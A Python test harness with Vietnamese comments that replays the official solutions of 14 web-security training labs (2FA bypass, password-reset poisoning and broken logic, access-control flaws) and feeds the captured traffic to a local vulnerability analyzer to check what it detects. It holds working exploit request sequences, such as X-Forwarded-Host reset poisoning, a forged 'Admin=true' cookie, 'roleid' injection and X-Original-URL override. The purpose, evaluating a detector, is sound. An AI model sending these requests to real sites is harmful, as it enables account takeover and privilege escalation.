"""Chụp giao dịch của 14 bài thực hành 2FA, đặt lại mật khẩu, kiểm soát truy cập rồi
đưa qua /family/<họ>/analyze và /sequence/analyze.

    PSW_STATE=<state.json> PASSIVE_STORE=<thư mục ngoài repo> \\
        python do_passive.py chup                 # chụp một lần, lưu giao dịch đầy đủ
    PASSIVE_STORE=... python do_passive.py phan_tich <tag> [--api http://127.0.0.1:8000]

Bước chụp gửi đúng các request của lời giải chính thức mà người kiểm thử sẽ gửi, kèm vài
request duyệt bình thường làm ca âm. Giao dịch đầy đủ nằm ngoài repo (có cookie phiên của
instance); raw/ chỉ giữ dòng request, mã trạng thái và kết quả phân tích. Nhờ tách hai
bước, cùng một bộ giao dịch được phân tích bằng cây mã trước và sau khi sửa.
"""

import argparse
import json
import os
import re
import sys
from pathlib import Path

import requests

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import academy  # noqa: E402

CASES = json.loads((academy.CASES / "passive_cases.json").read_text(encoding="utf-8"))
PATHS = json.loads((academy.CASES / "labs.json").read_text(encoding="utf-8"))


def exploit_server(visitor: academy.Visitor) -> str:
    page, _ = visitor.get("/")
    found = re.search(r"https://exploit-[0-9a-f]+\.exploit-server\.net", page.text)
    if not found:
        raise RuntimeError("không thấy exploit server của bài")
    return found.group(0)


def mfa_code(exploit: str) -> str:
    page = requests.get(exploit + "/email", timeout=40, headers={"User-Agent": academy.UA})
    return re.findall(r"security code is (\d+)", page.text)[0]


def item(transaction: dict, role: str | None = None, step: int | None = None) -> dict:
    out = {"transaction": transaction}
    if role:
        out["role"] = role
    if step is not None:
        out["step"] = step
    return out


def browse(base: str, *paths: str) -> dict:
    visitor = academy.Visitor(base)
    return {name: visitor.get(path)[1] for name, path in paths}


def mfa_simple_bypass(base):
    visitor = academy.Visitor(base)
    form = visitor.get("/login")[1]
    home = visitor.get("/")[1]
    fresh = academy.Visitor(base)
    password_step = fresh.login("carlos", "montoya")[1]
    account = fresh.get("/my-account?id=carlos")[1]
    return {
        "buoc_mat_khau": password_step,
        "bo_qua_buoc_ma": [item(password_step, step=0), item(account, step=1)],
        "form_dang_nhap": form,
        "trang_chu": home,
    }


def mfa_broken_logic(base):
    visitor = academy.Visitor(base)
    form = visitor.get("/login")[1]
    home = visitor.get("/")[1]
    fresh = academy.Visitor(base)
    fresh.login("wiener", "peter")
    fresh.session.cookies.set("verify", "carlos", domain=base.split("//")[1])
    for cookie in list(fresh.session.cookies):
        if cookie.name == "verify" and cookie.value != "carlos":
            fresh.session.cookies.clear(cookie.domain, cookie.path, cookie.name)
    code_page = fresh.get("/login2")[1]
    submit = fresh.post("/login2", data={"mfa-code": "0000"})[1]
    return {
        "mo_trang_ma_cho_tai_khoan_khac": code_page,
        "gui_ma_cho_tai_khoan_khac": submit,
        "form_dang_nhap": form,
        "trang_chu": home,
    }


def mfa_brute_force(base):
    visitor = academy.Visitor(base)
    form = visitor.get("/login")[1]
    home = visitor.get("/")[1]
    fresh = academy.Visitor(base)
    fresh.login("carlos", "montoya")
    data = {"mfa-code": "0000"}
    token = fresh.csrf("/login2")
    if token:
        data = {"csrf": token, **data}
    return {
        "gui_ma_sai": fresh.post("/login2", data=data)[1],
        "form_dang_nhap": form,
        "trang_chu": home,
    }


def reset_broken_logic(base):
    visitor = academy.Visitor(base)
    exploit = exploit_server(visitor)
    data = {"username": "wiener"}
    token = visitor.csrf("/forgot-password")
    if token:
        data = {"csrf": token, **data}
    request_reset = visitor.post("/forgot-password", data=data)[1]
    mail = requests.get(exploit + "/email", timeout=40, headers={"User-Agent": academy.UA})
    reset_token = re.findall(r"temp-forgot-password-token=([0-9A-Za-z]+)", mail.text)[0]
    path = f"/forgot-password?temp-forgot-password-token={reset_token}"
    form_page, open_form = visitor.get(path)
    body = {
        "temp-forgot-password-token": "",
        "username": "carlos",
        "new-password-1": "Password123!",
        "new-password-2": "Password123!",
    }
    csrf = re.search(r'name="csrf"[^>]*value="([^"]+)"', form_page.text)
    if csrf:
        body = {"csrf": csrf.group(1), **body}
    submit = visitor.post("/forgot-password?temp-forgot-password-token=", data=body)[1]
    return {
        "dat_lai_token_rong": submit,
        "yeu_cau_dat_lai": request_reset,
        "mo_form_dat_lai": open_form,
    }


def reset_poisoning_middleware(base):
    visitor = academy.Visitor(base)
    exploit = exploit_server(visitor)
    form = visitor.get("/forgot-password")[1]

    def forgot(username, headers=None):
        data = {"username": username}
        token = visitor.csrf("/forgot-password")
        if token:
            data = {"csrf": token, **data}
        return visitor.post("/forgot-password", data=data, headers=headers or {})[1]

    return {
        "yeu_cau_kem_x_forwarded_host": forgot(
            "carlos", {"X-Forwarded-Host": exploit.split("//")[1]}
        ),
        "yeu_cau_dat_lai": forgot("wiener"),
        "form_quen_mat_khau": form,
    }


def reset_brute_change(base):
    visitor = academy.Visitor(base)
    form = visitor.get("/login")[1]
    visitor.login("wiener", "peter")
    page, account = visitor.get("/my-account?id=wiener")
    body = {
        "username": "carlos",
        "current-password": "not-the-password",
        "new-password-1": "aaa",
        "new-password-2": "bbb",
    }
    csrf = re.search(r'name="csrf"[^>]*value="([^"]+)"', page.text)
    if csrf:
        body = {"csrf": csrf.group(1), **body}
    return {
        "doi_mat_khau_username_khac": visitor.post(
            "/my-account/change-password", data=body
        )[1],
        "trang_tai_khoan": account,
        "form_dang_nhap": form,
    }


def without_cookies(base: str, path: str, headers: dict | None = None) -> dict:
    response = requests.get(
        base + path,
        timeout=40,
        allow_redirects=False,
        headers={"User-Agent": academy.UA, "Accept-Encoding": "identity", **(headers or {})},
    )
    return academy.to_transaction(response)


def vac_unprotected_admin(base):
    robots = without_cookies(base, "/robots.txt")
    path = re.search(r"Disallow:\s*(/\S+)", robots["response"]["body"]).group(1)
    return {
        "robots": robots,
        "trang_quan_tri_khong_cookie": without_cookies(base, path),
        "trang_chu": without_cookies(base, "/"),
    }


def vac_unpredictable(base):
    # Đường dẫn quản trị đổi theo phiên, nên trang quản trị được gọi bằng chính phiên
    # vô danh đã nhận trang chủ: request có cookie session nhưng chưa đăng nhập.
    visitor = academy.Visitor(base)
    page, home = visitor.get("/")
    path = re.search(r"'(/admin-[0-9a-z]+)'", page.text).group(1)
    return {
        "trang_chu_co_script": home,
        "trang_quan_tri_phien_vo_danh": visitor.get(path)[1],
        # Mọi trang HTML của bài này đều nhúng đoạn script mang đường dẫn quản trị.
        "form_dang_nhap": without_cookies(base, "/login"),
        "tep_css": without_cookies(base, "/resources/css/labsEcommerce.css"),
    }


def vac_role_in_request_param(base):
    before = academy.Visitor(base)
    home = before.get("/")[1]
    form = before.get("/login")[1]
    visitor = academy.Visitor(base)
    visitor.login("wiener", "peter")
    for cookie in list(visitor.session.cookies):
        if cookie.name == "Admin":
            visitor.session.cookies.clear(cookie.domain, cookie.path, cookie.name)
    visitor.session.cookies.set("Admin", "true", domain=base.split("//")[1])
    return {
        "admin_voi_cookie_true": visitor.get("/admin")[1],
        "trang_chu_truoc_dang_nhap": home,
        "form_dang_nhap": form,
    }


def vac_role_in_profile(base):
    home = academy.Visitor(base).get("/")[1]
    visitor = academy.Visitor(base)
    visitor.login("wiener", "peter")
    plain = visitor.post("/my-account/change-email", json={"email": "a@example.com"})[1]
    with_role = visitor.post(
        "/my-account/change-email", json={"email": "b@example.com", "roleid": 2}
    )[1]
    return {
        "doi_email_kem_roleid": with_role,
        "doi_email_thuong": plain,
        "trang_chu_truoc_dang_nhap": home,
    }


def vac_url_based(base):
    return {
        "x_original_url": without_cookies(base, "/", {"X-Original-URL": "/admin"}),
        "admin_truc_tiep_bi_chan": without_cookies(base, "/admin"),
        "trang_chu": without_cookies(base, "/"),
    }


def _admin_pair(base, second):
    admin = academy.Visitor(base)
    admin.login("administrator", "admin")
    return [item(admin.get("/admin")[1], step=0), item(second(admin), step=1)]


def vac_method_based(base):
    user = academy.Visitor(base)
    user.login("wiener", "peter")
    refused = user.post("/admin-roles", data={"username": "wiener", "action": "upgrade"})[1]
    accepted = user.get("/admin-roles?username=wiener&action=upgrade")[1]
    return {
        "post_bi_tu_choi_roi_get_duoc_nhan": [item(refused, step=0), item(accepted, step=1)],
        "post_bi_tu_choi": refused,
        "hai_request_cua_quan_tri_vien": _admin_pair(
            base,
            lambda admin: admin.post(
                "/admin-roles", data={"username": "carlos", "action": "upgrade"}
            )[1],
        ),
    }


def vac_referer_based(base):
    user = academy.Visitor(base)
    user.login("wiener", "peter")
    path = "/admin-roles?username=wiener&action=upgrade"
    refused = user.get(path)[1]
    accepted = user.get(path, headers={"Referer": base + "/admin"})[1]
    return {
        "khong_referer_roi_co_referer": [item(refused, step=0), item(accepted, step=1)],
        "khong_referer_bi_tu_choi": refused,
        "hai_request_cua_quan_tri_vien": _admin_pair(
            base,
            lambda admin: admin.get(
                "/admin-roles?username=carlos&action=upgrade",
                headers={"Referer": base + "/admin"},
            )[1],
        ),
    }


def vac_multi_step(base):
    user = academy.Visitor(base)
    user.login("wiener", "peter")
    data = {"username": "wiener", "action": "upgrade"}
    refused = user.post("/admin-roles", data=data)[1]
    accepted = user.post("/admin-roles", data={**data, "confirmed": "true"})[1]
    return {
        "buoc_mot_bi_tu_choi_roi_buoc_hai_duoc_nhan": [
            item(refused, step=0),
            item(accepted, step=1),
        ],
        "buoc_mot_bi_tu_choi": refused,
        "hai_request_cua_quan_tri_vien": _admin_pair(
            base,
            lambda admin: admin.post(
                "/admin-roles", data={"username": "carlos", "action": "upgrade"}
            )[1],
        ),
    }


SCENARIOS = {
    "mfa-simple-bypass": mfa_simple_bypass,
    "mfa-broken-logic": mfa_broken_logic,
    "mfa-brute-force": mfa_brute_force,
    "reset-broken-logic": reset_broken_logic,
    "reset-poisoning-middleware": reset_poisoning_middleware,
    "reset-brute-change": reset_brute_change,
    "vac-unprotected-admin": vac_unprotected_admin,
    "vac-unprotected-admin-unpredictable": vac_unpredictable,
    "vac-role-in-request-param": vac_role_in_request_param,
    "vac-role-in-profile": vac_role_in_profile,
    "vac-url-based": vac_url_based,
    "vac-method-based": vac_method_based,
    "vac-referer-based": vac_referer_based,
    "vac-multi-step": vac_multi_step,
}


def capture(store: Path, only: set[str]) -> None:
    store.mkdir(parents=True, exist_ok=True)
    for lab in CASES["labs"]:
        key = lab["key"]
        target = store / f"{key}.json"
        if (only and key not in only) or target.exists():
            continue
        try:
            base = academy.launch(key, PATHS[key])
            captured = SCENARIOS[key](base)
        except Exception as exc:  # noqa: BLE001 - ghi lỗi hạ tầng, không dừng cả lượt
            print(f"[{key}] LỖI {exc!r}", flush=True)
            continue
        missing = {case["id"] for case in lab["ca"]} - set(captured)
        if missing:
            raise RuntimeError(f"{key}: thiếu ca {sorted(missing)}")
        target.write_text(
            json.dumps({"captured_at": academy.now(), "ca": captured}), encoding="utf-8"
        )
        print(f"[{key}] đã chụp {len(captured)} ca", flush=True)


def describe(value) -> list[dict]:
    items = value if isinstance(value, list) else [{"transaction": value}]
    return [academy.redact(entry["transaction"]) for entry in items]


def analyse(store: Path, tag: str, api: str) -> None:
    out_dir = academy.RAW / f"passive_{tag}"
    out_dir.mkdir(parents=True, exist_ok=True)
    for lab in CASES["labs"]:
        key, family = lab["key"], lab["family"]
        captured = json.loads((store / f"{key}.json").read_text(encoding="utf-8"))
        rows = []
        for case in lab["ca"]:
            value = captured["ca"][case["id"]]
            if case["loai"] == "seq":
                response = requests.post(
                    f"{api}/api/v1/sequence/analyze",
                    json={"family": family, "items": value},
                    timeout=120,
                )
            else:
                response = requests.post(
                    f"{api}/api/v1/family/{family}/analyze", json=value, timeout=120
                )
            findings = response.json().get("findings", []) if response.ok else []
            rows.append(
                {
                    **case,
                    "http": response.status_code,
                    "giao_dich": describe(value),
                    "findings": [
                        {k: f[k] for k in ("weakness", "cwe", "severity", "confidence")}
                        for f in findings
                        if f.get("cwe")
                    ],
                }
            )
        (out_dir / f"{key}.json").write_text(
            json.dumps(
                {"key": key, "family": family, "captured_at": captured["captured_at"],
                 "ca": rows},
                ensure_ascii=False,
                indent=1,
            ),
            encoding="utf-8",
        )
        print(
            f"[{key}] "
            + " | ".join(
                f"{row['id']}: {[f['weakness'][:38] for f in row['findings']] or '–'}"
                for row in rows
            ),
            flush=True,
        )


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("buoc", choices=("chup", "phan_tich"))
    parser.add_argument("tag", nargs="?", default="")
    parser.add_argument("--api", default="http://127.0.0.1:8000")
    parser.add_argument("--chi", default="")
    args = parser.parse_args()
    store = Path(os.environ["PASSIVE_STORE"])
    if args.buoc == "chup":
        capture(store, {key for key in args.chi.split(",") if key})
    else:
        analyse(store, args.tag, args.api)


if __name__ == "__main__":
    main()
